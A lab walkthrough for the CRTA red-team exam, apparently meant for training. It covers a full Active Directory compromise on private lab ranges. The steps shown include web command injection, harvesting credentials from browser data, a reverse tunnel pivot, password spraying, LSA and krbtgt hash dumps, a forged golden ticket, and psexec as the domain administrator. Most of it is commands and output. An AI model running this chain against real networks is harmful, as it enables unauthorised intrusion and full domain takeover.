# CRTA Lab Walkthrough

## Scope

| Network | Range | Notes |
|---|---|---|
| VPN | 10.10.200.0/24 | |
| External | 192.168.80.0/24 | .1 out of scope |
| Internal | 192.168.98.0/24 | .1 out of scope |

---

## Phase 1: External Foothold

### Host Discovery

```bash
nmap -sn 192.168.80.0/24
```

> If ping is blocked, scan directly: `nmap -sC -sV 192.168.80.10`

### Web App Enumeration

Port 80 is open. The site has a signup page that accepts arbitrary credentials. After logging in, traffic analysis reveals a newsletter email field that's injectable.

**Command injection in email field** leads to reading `/etc/passwd`, which exposes a privileged user and their credentials.

### SSH Access

```bash
ssh privilege@192.168.80.10
```

---

## Phase 2: Internal Enumeration

### Network Interfaces

The compromised machine has a second NIC connected to `192.168.98.0/24`.

### Firefox Credential Extraction

```bash
ls -la .mozilla/
cd .mozilla/firefox/b2rri1qd.default-release

sqlite3 places.sqlite
.tables
select * from moz_bookmarks;
```

Bookmarks contain credentials for internal systems.

---

## Phase 3: Pivoting with Ligolo-ng

### Attacker Setup

```bash
# Download proxy and agent
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz

# Create tun interface
sudo ip tuntap add user <your_user> mode tun ligolo
sudo ip route del 192.168.98.0/24 dev tun0
sudo ip link set ligolo up
sudo ip route add 192.168.98.0/24 dev ligolo

# Start proxy
./proxy -selfcert -laddr 0.0.0.0:443
```

### Victim Setup

```bash
./agent -connect 10.10.200.X:443 -ignore-cert
```

### Activate Tunnel

```
session
list_tunnels
start
```

---

## Phase 4: Internal Network Access

### Host Discovery

```bash
nmap -sn 192.168.98.0/24
# Hosts: 192.168.98.2, .15, .30, .120
```

### Credential Spraying

```bash
cat target.txt
192.168.98.2
192.168.98.15
192.168.98.30
192.168.98.120

crackmapexec --verbose smb target.txt -u john -p 'User1@#$%6'
```

`john` is local admin on `192.168.98.30` (MGMT).

### LSA Dump

```bash
crackmapexec --verbose smb 192.168.98.30 -u john -p 'User1@#$%6' --lsa
```

Recovers cleartext creds for `corpmngr`.

### Spray Again

```bash
crackmapexec --verbose smb target.txt -u corpmngr -p 'User4&*&*'
```

`corpmngr` is local admin on `192.168.98.120` (CDC — Child Domain Controller).

---

## Phase 5: Child Domain Compromise

### Update /etc/hosts

```
192.168.98.2    warfare.corp dc01.warfare.corp
192.168.98.120  child.warfare.corp cdc.child.warfare.corp
```

### Dump krbtgt Hash

```bash
secretsdump.py -debug child/corpmngr:'User4&*&*'@cdc.child.warfare.corp -just-dc-user 'child\krbtgt'
```

```
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:e57dd34c1871b7a23fb17a77dec9b900
krbtgt:aes256-cts-hmac-sha1-96:ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2
```

### SID Extraction

```bash
lookupsid.py child/corpmngr:'User4&*&*'@child.warfare.corp
lookupsid.py child/corpmngr:'User4&*&*'@warfare.corp
```

| Field | Value |
|---|---|
| krbtgt AES256 | `ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2` |
| Parent SID | `S-1-5-21-3375883379-808943238-3239386119` |
| Child SID | `S-1-5-21-3754860944-83624914-1883974761` |

---

## Phase 6: Golden Ticket Attack (Child to Parent)

### Forge Ticket

```bash
ticketer.py \
  -domain child.warfare.corp \
  -aesKey ad8c273289e4c511b4363c43c08f9a5aff06f8fe002c10ab1031da11152611b2 \
  -domain-sid S-1-5-21-3754860944-83624914-1883974761 \
  -groups 516 \
  -user-id 1106 \
  -extra-sid S-1-5-21-3375883379-808943238-3239386119-516,S-1-5-9 \
  'corpmngr'
```

### Request Service Ticket

```bash
export KRB5CCNAME=corpmngr.ccache

getST.py -spn 'CIFS/dc01.warfare.corp' -k -no-pass child.warfare.corp/corpmngr -debug

export KRB5CCNAME=corpmngr@CIFS_dc01.warfare.corp@WARFARE.CORP.ccache
```

---

## Phase 7: Parent Domain Controller

### Dump Administrator Hash

```bash
secretsdump.py -k -no-pass dc01.warfare.corp -just-dc-user 'warfare\Administrator' -debug
```

### PSExec as Administrator

```bash
psexec.py -debug 'warfare/Administrator@dc01.warfare.corp' \
  -hashes aad3b435b51404eeaad3b435b51404ee:a2f7b77b62cd97161e18be2ffcfdfd60
```

Domain fully compromised.
